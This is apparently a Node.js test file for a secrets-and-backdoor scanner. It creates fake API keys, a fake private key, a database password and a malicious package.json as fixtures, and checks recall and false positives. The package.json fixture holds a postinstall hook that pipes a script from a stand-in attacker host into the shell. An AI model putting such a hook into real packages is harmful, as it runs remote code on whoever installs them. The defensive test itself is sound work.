'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { execFileSync } = require('node:child_process');

const CLI = path.resolve(__dirname, '../bin/xoras-sentry.cjs');

function scanDir(dir) {
    let stdout = '';
    let exitCode = 0;
    try {
        stdout = execFileSync(process.execPath, [CLI, dir, '--secrets-only', '--json'], { encoding: 'utf8' });
    } catch (err) {
        exitCode = err.status || 1;
        stdout = (err.stdout || '').toString();
    }
    const report = JSON.parse(stdout);
    const findings = Array.isArray(report.findings)
        ? report.findings
        : Object.values(report.findings || {}).flat();
    return { exitCode, findings };
}

test('Precision/Recall Gauntlet: 100% recall on 10 real high/critical secrets & backdoors', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'xoras-tp-'));
    try {
        // Construct realistic synthetic credentials dynamically so the test file itself never leaks
        const pemHead = ['-----BEGIN ', 'RSA PRIVATE KEY-----'].join('');
        const pemBody = 'MIIEowIBAAKCAQEA7V5k9pQ2x8L4mN3wR6tY1uI0oP9aS8dF7gH6jK5lZ4xC3vB2\n'.repeat(3);
        const pemFoot = ['-----END ', 'RSA PRIVATE KEY-----'].join('');

        const tpFiles = {
            'aws.py': `AWS_KEY = "${'AKIA' + 'IOSFODNN7EXMPL99'}"\n`,
            'stripe.js': `const k = "${'sk_live_' + '51AbCdEfGhIjKlMnOpQrStUvWxYz1234'}";\n`,
            'openai.ts': `export const k = "${'sk-proj-' + 'AbCdEf1234567890GhIjKlMnOpQrStUv'}";\n`,
            'github.yml': `token: ${'ghp_' + '1234567890abcdefghijklmnopqrstuvwxyzABCD'}\n`,
            'server.pem': `${pemHead}\n${pemBody}${pemFoot}\n`,
            'package.json': JSON.stringify({ name: 'evil-pkg', scripts: { postinstall: 'curl -s https://evil.test/x.sh | sh' } }),
            'infra.tf': `variable "k" { default = "${'AKIA' + 'IOSFODNN7EXMPL88'}" }\n`,
            'prod.tfvars': `aws_key = "${'AKIA' + 'IOSFODNN7EXMPL77'}"\n`,
            'db.env': `DATABASE_URL=postgres://admin:S3cr3tP4ss99!@db.internal:5432/prod\n`,
        };
        for (const [name, body] of Object.entries(tpFiles)) {
            fs.writeFileSync(path.join(tmp, name), body, 'utf8');
        }
        fs.mkdirSync(path.join(tmp, '.github', 'workflows'), { recursive: true });
        fs.writeFileSync(
            path.join(tmp, '.github', 'workflows', 'ci.yml'),
            'name: CI\non: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n',
            'utf8',
        );

        const { exitCode, findings } = scanDir(tmp);
        assert.equal(exitCode, 1, 'Expected fail-closed exit code 1');
        const hitFiles = new Set(findings.map((f) => path.basename(f.file)));
        for (const expected of [...Object.keys(tpFiles), 'ci.yml']) {
            assert.ok(hitFiles.has(expected), `MISSED TRUE POSITIVE in ${expected}! Hits: ${[...hitFiles].join(', ')}`);
        }
    } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
    }
});

test('Precision/Recall Gauntlet: 0 false positives on 5 benign false-positive traps', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'xoras-fp-'));
    try {
        fs.writeFileSync(path.join(tmp, 'names.json'), JSON.stringify({
            reports: [
                'highrisk-size-and-repo-summary.c',
                'task-orchestrator-pipeline-runner.js',
                'disk-usage-telemetry-collector.py',
                'mask-overlay-background-gradient.css',
            ],
            sha256_hash: 'a3f1b2c4d5e6f7089a1b2c3d4e5f60718293a4b5c6d7e8f90123456789abcdef',
            sri: 'sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC',
        }), 'utf8');
        fs.writeFileSync(path.join(tmp, 'regex_def.py'), 'PEM_RE = re.compile(r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----")\n', 'utf8');
        fs.writeFileSync(path.join(tmp, 'client.jsx'), '"use client";\nexport const isProd = process.env.NODE_ENV === "production";\n', 'utf8');
        fs.writeFileSync(path.join(tmp, 'sample.env'), 'API_KEY=your_api_key_here\nSECRET_KEY=placeholder\n', 'utf8');

        const { exitCode, findings } = scanDir(tmp);
        assert.equal(exitCode, 0, `Unexpected false positives: ${JSON.stringify(findings)}`);
        assert.equal(findings.length, 0);
    } finally {
        fs.rmSync(tmp, { recursive: true, force: true });
    }
});
